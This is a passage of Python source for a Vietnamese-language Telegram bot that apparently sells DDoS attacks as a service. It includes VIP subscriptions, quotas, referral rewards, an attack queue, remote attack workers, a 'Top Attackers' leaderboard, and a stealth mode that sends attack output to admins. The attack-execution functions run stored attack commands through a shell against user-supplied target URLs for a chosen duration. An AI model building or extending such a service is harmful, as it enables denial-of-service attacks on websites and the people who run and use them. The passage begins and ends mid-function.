        exp = _parse_vip_expiry(cfg['expires_at'])
        if exp:
            new_exp = (exp + timedelta(days=vip_days)).strftime('%d-%m-%Y %H:%M')
            db_query('UPDATE vip_users SET expires_at=? WHERE user_id=?', (new_exp, referrer_id))
            invalidate_vip_cache(referrer_id)
            reward_type = 'vip_days'
            amount = vip_days

    if reward_type == 'quota':
        db_query('INSERT OR IGNORE INTO joined_users (user_id) VALUES (?)', (referrer_id,))
        db_query(
            'UPDATE joined_users SET bonus_quota = COALESCE(bonus_quota, 0) + ? WHERE user_id=?',
            (quota_bonus, referrer_id)
        )
        amount = quota_bonus

    db_query(
        'INSERT OR IGNORE INTO referrals (referred_id, referrer_id, created_at, reward_type, reward_amount) '
        'VALUES (?, ?, ?, ?, ?)',
        (new_id, referrer_id, get_thoi_gian_vn(), reward_type, amount)
    )

    if context and getattr(context, 'bot', None):
        reward_text = f"+{amount} ngày VIP" if reward_type == 'vip_days' else f"+{amount} quota"
        try:
            await context.bot.send_message(
                chat_id=referrer_id,
                text=(
                    "🎉 <b>Bạn vừa nhận thưởng giới thiệu!</b>\n\n"
                    f"👤 User mới: <code>{new_id}</code>\n"
                    f"🎁 Phần thưởng: <b>{reward_text}</b>"
                ),
                parse_mode='HTML'
            )
        except Exception:
            pass
    return reward_type, amount


async def set_referral_command(update, context):
    if not is_admin(update.message.from_user.id): return
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private: return

    if len(context.args) < 2:
        vip_days, quota_bonus = _referral_settings()
        return await update.message.reply_text(
            "🎁 <b>Cấu hình referral</b>\n\n"
            f"💎 VIP còn hạn: <b>+{vip_days} ngày</b>\n"
            f"🎫 Member: <b>+{quota_bonus} quota</b>\n\n"
            "📝 <code>/setreferral [vip_days] [quota_bonus]</code>",
            parse_mode='HTML'
        )
    try:
        vip_days = int(context.args[0])
        quota_bonus = int(context.args[1])
    except ValueError:
        return await update.message.reply_text("⚠️ <b>Tham số phải là số!</b>", parse_mode='HTML')
    if vip_days < 0 or quota_bonus < 0:
        return await update.message.reply_text("⚠️ <b>Giá trị phải ≥ 0!</b>", parse_mode='HTML')
    db_query('REPLACE INTO settings (key, value) VALUES ("referral_vip_days", ?)', (str(vip_days),))
    db_query('REPLACE INTO settings (key, value) VALUES ("referral_quota_bonus", ?)', (str(quota_bonus),))
    await update.message.reply_text(
        f"✅ <b>Đã cập nhật referral</b>\n"
        f"💎 VIP: <b>+{vip_days} ngày</b>\n"
        f"🎫 Member: <b>+{quota_bonus} quota</b>",
        parse_mode='HTML'
    )


async def show_tasks_menu(update, context, answer=True):
    q = update.callback_query
    if answer:
        await safe_cb_answer(q)
    user_id = q.from_user.id

    lines = ["📋 <b>Task của tôi</b>", ""]
    kb_rows = []
    queued = [job for job in attack_queue if job['user_id'] == user_id]

    spam_info = looping_tasks.get(user_id)
    if spam_info:
        lines.append("🔄 <b>Auto Spam</b>")
        lines.append(f"🎯 {escape(str(spam_info.get('target', '?')))}")
        lines.append("")
        kb_rows.append([InlineKeyboardButton("🛑 Hủy Auto Spam", callback_data="task:cancel:spam")])

    sched = [(tid, info) for tid, info in scheduled_tasks.items() if info.get('user_id') == user_id]
    if sched:
        db_rows = db_query(
            'SELECT task_id, run_at, method, time FROM scheduled_jobs WHERE user_id=?',
            (user_id,), fetch=True
        ) or []
        info_by_id = {r[0]: r for r in db_rows}
        lines.append("⏰ <b>Lịch hẹn</b>")
        for tid, info in sched:
            row = info_by_id.get(tid)
            if row:
                lines.append(
                    f"• <code>{escape(str(tid))}</code> — {escape(str(row[2]))} · {row[3]}s\n"
                    f"  🕒 {escape(str(row[1]))}\n"
                    f"  🎯 {escape(str(info.get('target', '?')))}"
                )
            else:
                lines.append(f"• <code>{escape(str(tid))}</code> — {escape(str(info.get('target', '?')))}")
            kb_rows.append([InlineKeyboardButton(
                f"🛑 Hủy lịch {tid}", callback_data=f"task:cancel:sched:{tid}"
            )])
        lines.append("")

    if queued:
        lines.append("⏳ <b>Đang chờ</b>")
        for job in queued:
            pos = attack_queue.index(job) + 1
            kind_label = "Auto Spam" if job['kind'] == 'spam' else "Tấn công"
            lines.append(
                f"• <code>Q{job['seq']}</code> · {kind_label} · vị trí <b>#{pos}</b>\n"
                f"  🎯 {escape(str(job['url']))}\n"
                f"  🔥 {escape(str(job['method_name']))} · {job['attack_time']}s"
            )
            kb_rows.append([InlineKeyboardButton(
                f"🛑 Hủy Q{job['seq']}", callback_data=f"task:cancel:queue:{job['seq']}"
            )])
        lines.append("")

    if not spam_info and not sched and not queued:
        lines.append("<i>Chưa có task nào.</i>")
        lines.append("")
        lines.append("<i>Dùng /attack, /spam hoặc /schedule để tạo task.</i>")

    if spam_info or sched or queued:
        kb_rows.append([InlineKeyboardButton("🛑 Dừng tất cả task", callback_data="task:stopall")])

    kb_rows.append([
        InlineKeyboardButton("🔄 Làm mới", callback_data="menu:tasks"),
        InlineKeyboardButton("◀️ Quay lại", callback_data="menu:main"),
    ])

    await edit_or_reply(q.message, "\n".join(lines), InlineKeyboardMarkup(kb_rows))


async def tasks_command(update, context):
    if await check_private_block(update): return
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private: return
    await show_tasks_menu(_fake_callback_update(update), context)


async def cancel_task_callback(update, context):
    q = update.callback_query
    user_id = q.from_user.id
    parts = q.data.split(":")

    if len(parts) >= 2 and parts[1] == "stopall":
        stopped = _stop_user_tasks(user_id)
        stopped['remote'] = await _stop_user_remote_jobs(user_id)
        total = sum(stopped.values())
        await safe_cb_answer(q, f"✅ Đã dừng {total} task." if total else "Không có task nào.")
        await show_tasks_menu(update, context, answer=False)
        return

    kind = parts[2] if len(parts) >= 3 else ""

    if kind == "spam":
        info = looping_tasks.get(user_id)
        if not info:
            await safe_cb_answer(q, "❌ Không có Auto Spam nào đang chạy.", show_alert=True)
        else:
            info['task'].cancel()
            looping_tasks.pop(user_id, None)
            await safe_cb_answer(q, "✅ Đã hủy Auto Spam.")
    elif kind == "sched" and len(parts) >= 4:
        task_id = parts[3].upper()
        info = scheduled_tasks.get(task_id)
        if not info:
            db_query('DELETE FROM scheduled_jobs WHERE task_id=?', (task_id,))
            await safe_cb_answer(q, "❌ Không tìm thấy lịch.", show_alert=True)
        elif info.get('user_id') != user_id and not is_admin(user_id):
            await safe_cb_answer(q, "🚫 Không có quyền hủy lịch này!", show_alert=True)
        else:
            info['task'].cancel()
            scheduled_tasks.pop(task_id, None)
            paused_tasks.pop(task_id, None)
            db_query('DELETE FROM scheduled_jobs WHERE task_id=?', (task_id,))
            await safe_cb_answer(q, f"✅ Đã hủy lịch {task_id}.")
    elif kind == "queue" and len(parts) >= 4:
        seq = parts[3]
        job = next(
            (j for j in attack_queue if str(j['seq']) == seq and j['user_id'] == user_id),
            None
        )
        if not job:
            await safe_cb_answer(q, "❌ Không tìm thấy task trong hàng đợi.", show_alert=True)
        else:
            attack_queue.remove(job)
            await safe_cb_answer(q, f"✅ Đã hủy Q{seq}.")
    else:
        await safe_cb_answer(q, "⚠️ Yêu cầu không hợp lệ!", show_alert=True)

    await show_tasks_menu(update, context, answer=False)


async def menu_dispatcher(update, context):
    q = update.callback_query
    data = q.data

    if data == "menu:main":
        await safe_cb_answer(q)
        await show_main_menu(update, context, edit=True)
    elif data == "menu:attack":
        await show_attack_menu(update, context)
    elif data == "menu:tools":
        await show_tools_menu(update, context)
    elif data == "menu:vip":
        await show_vip_menu(update, context)
    elif data == "menu:profile":
        await show_profile_menu(update, context)
    elif data == "menu:tasks":
        await show_tasks_menu(update, context)
    elif data == "menu:history":
        await safe_cb_answer(q)
        await history_paginated(update, context, 1)
    elif data == "menu:stats":
        await safe_cb_answer(q)
        await personal_stats(update, context)
    elif data == "menu:quota":
        await safe_cb_answer(q)
        await quota_screen(update, context)
    elif data == "menu:status":
        await safe_cb_answer(q)
        await status_screen(update, context)
    elif data == "menu:referral":
        await safe_cb_answer(q)
        await referral_screen(update, context)
    elif data.startswith("history:page:"):
        page = int(data.split(":")[2])
        await safe_cb_answer(q)
        await history_paginated(update, context, page)
    elif data == "vip:renew":
        await show_renew_menu(update, context)
    elif data == "vip:renew:confirm":
        await confirm_vip_renew(update, context)
    elif data.startswith("methods:page:"):
        page = int(data.split(":")[2])
        await safe_cb_answer(q)
        await methods_paginated(update, context, page)
    elif data.startswith("logs:page:"):
        page = int(data.split(":")[2])
        await safe_cb_answer(q)
        await logs_paginated(update, context, page)
    elif data.startswith("task:"):
        await cancel_task_callback(update, context)
    elif data == "noop":
        await safe_cb_answer(q)
    elif data.startswith("cmd:"):
        cmd = data.split(":", 1)[1]
        if cmd == "top":
            await safe_cb_answer(q)
            await leaderboard(update, context)
        else:
            await show_command_tip(update, context)
    else:
        await safe_cb_answer(q, "⚠️ Lệnh không hợp lệ!", show_alert=True)


async def help_group(update, context):
    is_private = update.message.chat.type == 'private'
    user_id = update.message.from_user.id
    if get_stealth_mode() and not is_private:
        return
    if is_private:
        was_joined = bool(db_query(
            'SELECT 1 FROM joined_users WHERE user_id=?', (user_id,), fetch=True
        ))
        referrer_id = None
        args = getattr(context, 'args', None) or []
        if args and args[0].startswith('ref_'):
            try:
                referrer_id = int(args[0][4:])
            except ValueError:
                referrer_id = None
        db_query('INSERT OR IGNORE INTO joined_users (user_id) VALUES (?)', (user_id,))
        if referrer_id and not was_joined:
            await process_referral(update, context, referrer_id)
    await show_main_menu(update, context)


# ═══════════════════════════════════════════════════════════════
#                    👤 USER COMMANDS
# ═══════════════════════════════════════════════════════════════

async def toggle_botro(update, context):
    if not is_admin(update.message.from_user.id): return
    current_mode = get_stealth_mode()
    new_mode = not current_mode
    set_stealth_mode(new_mode)
    status_text = "🟢 BẬT (Chỉ Private)" if new_mode else "🔴 TẮT (Group + Private)"
    await update.message.reply_text(
        "👻 <b>Chế độ Botro</b>\n\n"
        f"📡 Trạng thái: <b>{status_text}</b>",
        parse_mode='HTML'
    )


async def thong_tin_vip(update, context):
    if await check_private_block(update): return
    user_id = update.message.from_user.id
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private: return
    await update.message.reply_text(_build_profile_text(user_id), parse_mode='HTML')


async def xem_gia_vip(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if await check_private_block(update): return
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private: return

    text, rows = _build_vip_text(update.message.from_user.id)
    kb_rows = []
    buy_buttons = [
        InlineKeyboardButton(f"💬 Mua {name}", url="https://t.me/zentra999")
        for name, *_ in rows
    ]
    for i in range(0, len(buy_buttons), 2):
        kb_rows.append(buy_buttons[i:i + 2])
    kb_rows.append([InlineKeyboardButton("📢 Tham gia nhóm", url=GROUP_LINK)])
    await update.message.reply_text(text, parse_mode='HTML', reply_markup=InlineKeyboardMarkup(kb_rows))


async def check_website(update, context):
    if await check_private_block(update): return
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private: return

    if len(context.args) < 1:
        return await update.message.reply_text("⚠️ <b>Cú pháp:</b> /check [url]", parse_mode='HTML')

    url = context.args[0]
    if not url.startswith(('http://', 'https://')): url = 'https://' + url
    sent_msg = await update.message.reply_text(f"🔍 <i>Đang kiểm tra...</i>", parse_mode='HTML')

    try:
        st = time.time()
        resp = await fetch_with_retry(url)
        ms = round((time.time() - st) * 1000, 2)
        sc = resp.status_code
        icon = "🟢" if 200 <= sc < 300 else "🟡" if sc < 400 else "🔴"
        res = (
            "🌐 <b>Kết quả kiểm tra</b>\n\n"
            f"🎯 {escape(url)}\n"
            f"🚦 Status: {icon} <b>{sc}</b>\n"
            f"⚡ Ping: <b>{ms}ms</b>\n\n"
            f"🕒 {get_thoi_gian_vn()}"
        )
    except Exception:
        res = (
            "❌ <b>Kết nối thất bại</b>\n\n"
            f"🎯 {escape(url)}\n"
            "🚫 Không thể kết nối!"
        )
    await sent_msg.edit_text(res, parse_mode='HTML')


async def danh_sach_phuong_thuc(update, context):
    if await check_private_block(update): return
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private: return

    methods_data = get_all_methods()
    if not methods_data:
        return await update.message.reply_text("📭 <i>Chưa có method!</i>", parse_mode='HTML')

    vip, free = [], []
    for name, data in methods_data.items():
        if not data.get('enabled', 1):
            continue
        line = (
            f"▸ <b>{escape(str(name))}</b> • "
            f"{escape(str(data.get('type', 'UNK')))} • "
            f"{escape(str(data.get('category') or 'Chung'))} • {data['time']}s"
        )
        (vip if data.get('visibility') == 'VIP' else free).append(line)

    msg = "🧬 <b>Danh sách Methods</b>\n\n"
    if vip:
        msg += "👑 <b>VIP ONLY</b>\n" + "\n".join(vip) + "\n\n"
    if free:
        msg += "🔰 <b>FREE TIER</b>\n" + "\n".join(free) + "\n\n"
    msg += "💡 <i>Nâng cấp VIP để mở khóa toàn bộ</i>"

    if len(msg) > 4000:
        for i in range(0, len(msg), 3800):
            await update.message.reply_text(msg[i:i+3800], parse_mode='HTML')
    else:
        await update.message.reply_text(msg, parse_mode='HTML')


async def leaderboard(update, context):
    q = update.callback_query if getattr(update, 'callback_query', None) else None
    if not q:
        if await check_private_block(update): return
        is_private = update.message.chat.type == 'private'
        if get_stealth_mode() and not is_private: return

    top = db_query('SELECT username, COUNT(*) as c FROM attack_logs GROUP BY user_id ORDER BY c DESC LIMIT 10', fetch=True)
    back_kb = InlineKeyboardMarkup([[InlineKeyboardButton("◀️ Quay lại", callback_data="menu:main")]])

    if not top:
        if q:
            await edit_or_reply(q.message, "📭 <b>Chưa có dữ liệu xếp hạng.</b>", back_kb)
        else:
            await update.message.reply_text("📭 <b>Chưa có dữ liệu!</b>", parse_mode='HTML')
        return

    medals = ["🥇", "🥈", "🥉"]
    msg = "🏆 <b>Top Attackers</b>\n\n"
    for i, (u, c) in enumerate(top):
        icon = medals[i] if i < 3 else f" {i+1}."
        msg += f"{icon} <b>{escape(u or 'Ẩn danh')}</b> — {c} lần\n"

    if q:
        await edit_or_reply(q.message, msg, back_kb)
    else:
        await update.message.reply_text(msg, parse_mode='HTML')


async def create_ticket(update, context):
    if await check_private_block(update): return
    user_id = update.message.from_user.id
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private: return

    if len(context.args) < 1:
        return await update.message.reply_text("⚠️ /ticket [nội dung]", parse_mode='HTML')

    content = ' '.join(context.args)[:500]
    now = get_thoi_gian_vn()
    db_query('INSERT INTO tickets (user_id, content, created_at) VALUES (?, ?, ?)', (user_id, content, now))
    ticket_id = db_query('SELECT last_insert_rowid()', fetch=True)[0][0]

    username = update.message.from_user.username or update.message.from_user.first_name
    for admin in ORIGINAL_ADMINS:
        try:
            await context.bot.send_message(
                chat_id=admin,
                text=(
                    f"🎫 <b>NEW TICKET #{ticket_id}</b>\n"
                    f"👤 @{username} (<code>{user_id}</code>)\n"
                    f"🕒 {now}\n\n"
                    f"📝 {escape(content)}\n\n"
                    f"📝 Reply: /replyticket {ticket_id} [nội dung]"
                ),
                parse_mode='HTML'
            )
        except Exception:
            pass

    await update.message.reply_text(f"✅ <b>Ticket #{ticket_id} đã gửi!</b>", parse_mode='HTML')


async def reply_ticket(update, context):
    if not is_admin(update.message.from_user.id): return
    if len(context.args) < 2:
        return await update.message.reply_text("⚠️ /replyticket [id] [nội dung]", parse_mode='HTML')

    try:
        tid = int(context.args[0])
    except ValueError:
        return await update.message.reply_text("⚠️ ID không hợp lệ!", parse_mode='HTML')

    reply = ' '.join(context.args[1:])[:500]
    res = db_query('SELECT user_id FROM tickets WHERE id=?', (tid,), fetch=True)
    if not res:
        return await update.message.reply_text("❌ Ticket không tồn tại!", parse_mode='HTML')

    uid = res[0][0]
    db_query('UPDATE tickets SET status=?, reply=?, replied_at=? WHERE id=?',
             ('closed', reply, get_thoi_gian_vn(), tid))

    try:
        await context.bot.send_message(
            chat_id=uid,
            text=f"🎫 <b>Phản hồi Ticket #{tid}</b>\n\n📝 {escape(reply)}",
            parse_mode='HTML'
        )
    except Exception:
        pass

    await update.message.reply_text(f"✅ Đã phản hồi ticket #{tid}", parse_mode='HTML')


# ═══════════════════════════════════════════════════════════════
#                    💥 ATTACK EXECUTION
# ═══════════════════════════════════════════════════════════════

async def thuc_hien_tan_cong(command, update, method_name, context, user_id, is_stealth, is_private, attack_time=60):
    process = None
    start_time = time.time()
    stdout_data = b""
    stderr_data = b""

    try:
        process = await asyncio.create_subprocess_shell(
            command,
            preexec_fn=os.setsid if os.name != 'nt' else None,
            stdout=asyncio.subprocess.PIPE,
            stderr=asyncio.subprocess.PIPE
        )
        try:
            stdout_data, stderr_data = await asyncio.wait_for(
                process.communicate(),
                timeout=attack_time + 10
            )
            elapsed = time.time() - start_time
            rc = process.returncode

            if elapsed < 2 and rc != 0:
                err_preview = (stderr_data or b"").decode('utf-8', errors='ignore')[:300]
                res = (
                    "❌ <b>Script lỗi</b>\n\n"
                    f"🔥 Method: <b>{method_name.upper()}</b>\n"
                    f"⏱ Chạy được: <b>{elapsed:.2f}s</b>\n"
                    f"🔢 Exit code: <b>{rc}</b>\n\n"
                    f"📝 <b>Lỗi:</b>\n"
                    f"<pre>{escape(err_preview) if err_preview else '(no stderr)'}</pre>"
                )
            elif elapsed < 2 and rc == 0:
                out_preview = (stdout_data or b"").decode('utf-8', errors='ignore')[:200]
                res = (
                    "⚠️ <b>Script thoát ngay</b>\n\n"
                    f"🔥 Method: <b>{method_name.upper()}</b>\n"
                    f"⏱ Chạy được: <b>{elapsed:.2f}s</b>\n"
                    f"🔢 Exit code: <b>{rc}</b>\n\n"
                    f"📝 Output:\n<pre>{escape(out_preview) if out_preview else '(no output)'}</pre>"
                )
            else:
                res = (
                    "✅ <b>Tiến trình xong</b>\n\n"
                    f"🔥 Method: <b>{method_name.upper()}</b>\n"
                    f"⏱ Thời gian: <b>{elapsed:.1f}s</b>\n"
                    f"🎖 Status: <b>HOÀN TẤT</b>"
                )
        except asyncio.TimeoutError:
            try:
                if os.name != 'nt':
                    os.killpg(os.getpgid(process.pid), signal.SIGKILL)
                else:
                    process.kill()
            except Exception:
                pass
            res = (
                "⏹ <b>Hết thời gian</b>\n\n"
                f"🔥 Method: <b>{method_name.upper()}</b>\n⏱ Đã dừng sau {attack_time}s"
            )
    except asyncio.CancelledError:
        if process:
            try:
                if os.name != 'nt':
                    os.killpg(os.getpgid(process.pid), signal.SIGKILL)
                else:
                    process.kill()
            except Exception:
                pass
        res = (
            "⏹ <b>Đã dừng task</b>\n\n"
            f"🔥 Method: <b>{escape(method_name.upper())}</b>\n"
            "👤 <i>Bởi /stop</i>"
        )
    except Exception as e:
        logger.error(f"Attack error: {e}")
        res = (
            "❌ <b>Lỗi thực thi</b>\n\n"
            f"📝 <code>{escape(str(e)[:200])}</code>"
        )
    finally:
        active_users[user_id] -= 1
        if active_users[user_id] <= 0:
            del active_users[user_id]
        user_cooldowns[user_id] = time.time()

    logger.info(f"[ATTACK] user={user_id} method={method_name} cmd={command[:200]}")
    if stdout_data:
        logger.info(f"[STDOUT] {stdout_data.decode('utf-8', errors='ignore')[:500]}")
    if stderr_data:
        logger.warning(f"[STDERR] {stderr_data.decode('utf-8', errors='ignore')[:500]}")

    if is_stealth and not is_private:
        for admin in ORIGINAL_ADMINS:
            try:
                await context.bot.send_message(chat_id=admin, text=f"{res}\n\n<i>(Từ ID: {user_id})</i>", parse_mode='HTML')
            except Exception:
                pass
    else:
        try:
            await update.message.reply_text(res, parse_mode='HTML')
        except Exception:
            pass

    if not is_private:
        await _send_chat(
            context, user_id,
            f"🔔 <b>Task của bạn đã xong</b>\n\n{res}"
        )


async def _progress_updater(msg, total):
    start = time.time()
    try:
        while True:
            elapsed = time.time() - start
            if elapsed >= total: break
            pct = min(int(elapsed / total * 100), 99)
            bar = "▰" * (pct // 10) + "▱" * (10 - pct // 10)
            try:
                await msg.edit_text(
                    f"⏳ <b>Đang tấn công...</b>\n{bar} {pct}%\n⏱ {int(elapsed)}s / {total}s",
                    parse_mode='HTML'
                )
            except Exception:
                break
            await asyncio.sleep(5)
    except Exception:
        pass


async def _send_chat(context, chat_id, text, reply_markup=None):
    try:
        return await context.bot.send_message(
            chat_id=chat_id, text=text, parse_mode='HTML', reply_markup=reply_markup
        )
    except Exception:
        return None


async def _notify_queued_job(job, text):
    if job['is_private']:
        await _send_chat(job['context'], job['chat_id'], text)
        return
    # Nhóm: luôn gửi DM cho user; gửi thêm vào nhóm nếu không bật stealth.
    await _send_chat(job['context'], job['user_id'], text)
    if not job['is_stealth']:
        await _send_chat(job['context'], job['chat_id'], text)


def _queue_user_count(user_id):
    return sum(1 for job in attack_queue if job['user_id'] == user_id)


async def _enqueue_job(update, context, kind, user_id, username, method_name, command,
                       url, attack_time, ip, isp_info, is_vip, notify=True, replace_spam=False):
    global _queue_seq

    is_stealth = get_stealth_mode()
    is_private = update.message.chat.type == 'private'
    if _queue_user_count(user_id) >= MAX_QUEUE_PER_USER:
        if notify and (not is_stealth or is_private):
            await _send_chat(
                context, update.message.chat.id,
                "⏳ <b>Bạn đã có 1 task đang chờ trong hàng đợi!</b>\n"
                "Mỗi người chỉ được chờ 1 task một lúc.\n"
                "Vui lòng đợi task chạy hoặc hủy trong 📋 Task của tôi."
            )
        return None

    if kind == 'spam' and not replace_spam and any(
        job['user_id'] == user_id and job['kind'] == 'spam' for job in attack_queue
    ):
        if notify and (not is_stealth or is_private):
            await _send_chat(
                context, update.message.chat.id,
                "🔄 <b>Bạn đã có Auto Spam trong hàng đợi!</b>\n"
                "Vui lòng đợi hoặc hủy trong 📋 Task của tôi."
            )
        return None

    _queue_seq += 1
    job = {
        'seq': _queue_seq,
        'priority': 0 if (is_admin(user_id) or is_vip) else 1,
        'kind': kind,
        'user_id': user_id,
        'username': username,
        'chat_id': update.message.chat.id,
        'message_id': getattr(update.message, 'message_id', 0),
        'context': context,
        'update': update,
        'is_stealth': is_stealth,
        'is_private': is_private,
        'method_name': method_name,
        'command': command,
        'url': url,
        'attack_time': attack_time,
        'ip': ip,
        'isp_info': isp_info or {},
        'replace_spam': replace_spam,
        'queued_at': time.time(),
    }
    attack_queue.append(job)
    attack_queue.sort(key=lambda j: (j['priority'], j['seq']))

    if notify and (not is_stealth or is_private):
        pos = attack_queue.index(job) + 1
        kind_label = "Auto Spam" if kind == 'spam' else "Tấn công"
        await _send_chat(
            context, job['chat_id'],
            "⏳ <b>Đã vào hàng đợi</b>\n\n"
            f"📌 Vị trí: <b>#{pos}</b> · {kind_label}\n"
            f"🎯 {escape(url)}\n"
            f"🔥 <b>{escape(method_name.upper())}</b> · {attack_time}s\n\n"
            "💡 Xem/hủy trong 📋 <b>Task của tôi</b> hoặc dùng /tasks"
        )
    logger.info(f"[QUEUE] seq={job['seq']} user={user_id} kind={kind} method={method_name}")
    return job


def _worker_token():
    token = os.environ.get('WORKER_TOKEN') or get_system_setting('worker_token', '')
    if not token:
        token = secrets.token_urlsafe(24)
        db_query(
            'REPLACE INTO settings (key, value) VALUES ("worker_token", ?)',
            (token,)
        )
    return token


def _worker_online(worker, now=None):
    now = time.time() if now is None else now
    return now - worker.get('last_seen', 0) <= WORKER_TIMEOUT


def _should_use_remote_worker():
    mode = (get_system_setting("worker_mode", "auto") or "auto").lower()
    if mode == "off":
        return False
    if mode == "only":
        return True
    return any(_worker_online(w) for w in worker_registry.values())


def _worker_matches_job(worker, job):
    tags = [str(t).strip().lower() for t in (worker.get('tags') or []) if str(t).strip()]
    if not tags or 'all' in tags:
        return True
    category = str(job.get('category') or '').strip().lower()
    return not category or category in tags or 'any' in tags


async def _queue_remote_attack(update, context, user_id, username, method_name, command,
                               url, attack_time, is_stealth, is_private):
    job_id = 'R' + secrets.token_hex(6)
    method_info = get_all_methods().get(method_name, {})
    job = {
        'job_id': job_id,
        'user_id': user_id,
        'username': username,
        'chat_id': update.message.chat.id,
        'is_private': is_private,
        'is_stealth': is_stealth,
        'context': context,
        'update': update,
        'method_name': method_name,
        'command': command,
        'url': url,
        'attack_time': attack_time,
        'category': method_info.get('category', ''),
        'created_at': time.time(),
        'started_at': None,
        'worker_id': None,
        'finished': False,
    }
    remote_pending_jobs[job_id] = job
    logger.info(f"[WORKER] queued job={job_id} user={user_id} method={method_name}")
    return job


async def _finish_remote_job(job, status, stdout='', stderr='', elapsed=0.0, exit_code=None):
    if job.get('finished'):
        return
    job['finished'] = True

    user_id = job['user_id']
    active_users[user_id] -= 1
    if active_users[user_id] <= 0:
        del active_users[user_id]
    user_cooldowns[user_id] = time.time()

    wid = job.get('worker_id')
    if wid:
        worker = worker_registry.get(wid)
        if worker and worker.get('running', 0) > 0:
            worker['running'] -= 1

    method_name = job['method_name']
    if status == 'success':
        res = (
            "✅ <b>Tiến trình xong</b>\n\n"
            f"🔥 Method: <b>{escape(method_name.upper())}</b>\n"
            f"⏱ Thời gian: <b>{elapsed:.1f}s</b>\n"
            f"🎖 Status: <b>HOÀN TẤT</b>"
        )
    elif status == 'timeout':
        res = (
            "⏹ <b>Hết thời gian</b>\n\n"
            f"🔥 Method: <b>{escape(method_name.upper())}</b>\n"
            f"⏱ Đã dừng sau {job['attack_time']}s"
        )
    elif status == 'cancelled':
        res = (
            "⏹ <b>Đã dừng task</b>\n\n"
            f"🔥 Method: <b>{escape(method_name.upper())}</b>\n"
            "👤 <i>Bởi /stop</i>"
        )
    else:
        preview = (stderr or stdout or '').strip()[:300]
        res = (
            "❌ <b>Script lỗi</b>\n\n"
            f"🔥 Method: <b>{escape(method_name.upper())}</b>\n"
            f"⏱ Chạy được: <b>{elapsed:.2f}s</b>\n"
            f"🔢 Exit code: <b>{exit_code if exit_code is not None else '?'}</b>\n\n"
            f"📝 <b>Lỗi:</b>\n"
            f"<pre>{escape(preview) if preview else '(no output)'}</pre>"
        )

    context = job.get('context')
    update = job.get('update')
    if job['is_stealth'] and not job['is_private']:
        for admin in ORIGINAL_ADMINS:
            await _send_chat(context, admin, f"{res}\n\n<i>(Từ ID: {user_id})</i>")
    else:
        try:
            await update.message.reply_text(res, parse_mode='HTML')
        except Exception:
            await _send_chat(context, job['chat_id'], res)

    if not job['is_private']:
        await _send_chat(context, user_id, f"🔔 <b>Task của bạn đã xong</b>\n\n{res}")


async def _worker_watchdog_once():
    now = time.time()
    for wid, worker in list(worker_registry.items()):
        if now - worker.get('last_seen', 0) > WORKER_TIMEOUT:
            worker_registry.pop(wid, None)
            for jid, job in list(remote_running_jobs.items()):
                if job.get('worker_id') == wid:
                    remote_running_jobs.pop(jid, None)
                    await _finish_remote_job(
                        job, 'error', stderr='Worker mất kết nối',
                        elapsed=now - job.get('started_at', now)
                    )

    for jid, job in list(remote_running_jobs.items()):
        if now - job.get('started_at', now) > job.get('attack_time', 60) + REMOTE_JOB_GRACE:
            remote_running_jobs.pop(jid, None)
            await _finish_remote_job(
                job, 'timeout', elapsed=now - job.get('started_at', now)
            )

    for jid, job in list(remote_pending_jobs.items()):
        if now - job.get('created_at', now) > job.get('attack_time', 60) + 180:
            remote_pending_jobs.pop(jid, None)
            await _finish_remote_job(job, 'error', stderr='Không có worker nhận job')


async def _worker_watchdog_loop():
    while True:
        try:
            await _worker_watchdog_once()
        except asyncio.CancelledError:
            raise
        except Exception as e:
            logger.error(f"Worker watchdog error: {e}")
        await asyncio.sleep(10)


async def _start_attack_job(update, context, user_id, username, method_name, command,
                            url, attack_time, ip, isp_info, is_stealth, is_private):
    if not is_admin(user_id) and not has_quota(user_id):
        try:
            await update.message.reply_text(_quota_exhausted_text(user_id), parse_mode='HTML')
        except Exception:
            pass
        return

    log_attack(user_id, username, url, method_name, attack_time)

    dashboard = (
        "💥 <b>Bắt đầu tấn công</b>\n\n"
        "🎯 <b>MỤC TIÊU</b>\n"
        f"▸ URL: {escape(url)}\n▸ IP : {ip}\n▸ ISP: {escape(isp_info.get('isp', 'N/A'))}\n\n"
        "⚡ <b>CẤU HÌNH</b>\n"
        f"▸ Method  : <b>{escape(method_name.upper())}</b>\n▸ Duration: <b>{attack_time}s</b>\n"
        f"▸ Tác nhân: {escape(username)}\n▸ User ID : {user_id}\n\n"
        f"🕒 {get_thoi_gian_vn()}"
    )
    kb = InlineKeyboardMarkup([
        [InlineKeyboardButton("📊 CHECK HOST", url=f"https://check-host.net/check-http?host={url}")],
        [InlineKeyboardButton("🛑 DỪNG KHẨN CẤP", callback_data="pkill")]
    ])

    if is_stealth and not is_private:
        for admin in ORIGINAL_ADMINS:
            try:
                await context.bot.send_message(
                    chat_id=admin, text="🕵️ <b>[SHADOW]</b>\n" + dashboard,
                    parse_mode='HTML', reply_markup=kb
                )
            except Exception:
                pass
    else:
        try:
            sent = await update.message.reply_text(dashboard, parse_mode='HTML', reply_markup=kb)
            asyncio.create_task(auto_delete(sent, 60))
        except Exception:
            pass

    active_users[user_id] += 1

    progress_msg = None
    if not is_stealth and attack_time >= 30:
        try:
            progress_msg = await update.message.reply_text(
                "⏳ <b>Đang tấn công...</b>\n▱▱▱▱▱▱▱▱▱▱ 0%",
                parse_mode='HTML'
            )
        except Exception:
            pass

    if progress_msg:
        asyncio.create_task(_progress_updater(progress_msg, attack_time))

    if _should_use_remote_worker():
        await _queue_remote_attack(
            update, context, user_id, username, method_name, command,
            url, attack_time, is_stealth, is_private
        )
        return

    task = asyncio.create_task(thuc_hien_tan_cong(
        command, update, method_name, context, user_id, is_stealth, is_private, attack_time
    ))
    user_attack_tasks[user_id].add(task)

    def _cleanup_attack_task(t, uid=user_id):
        tasks = user_attack_tasks.get(uid)
        if tasks is not None:
            tasks.discard(t)
            if not tasks:
                user_attack_tasks.pop(uid, None)

    task.add_done_callback(_cleanup_attack_task)


async def _start_spam_job(update, context, user_id, username, method_name, command,
                          url, attack_time, ip, isp_info, is_stealth, is_private):
    if not is_admin(user_id) and not has_quota(user_id):
        try:
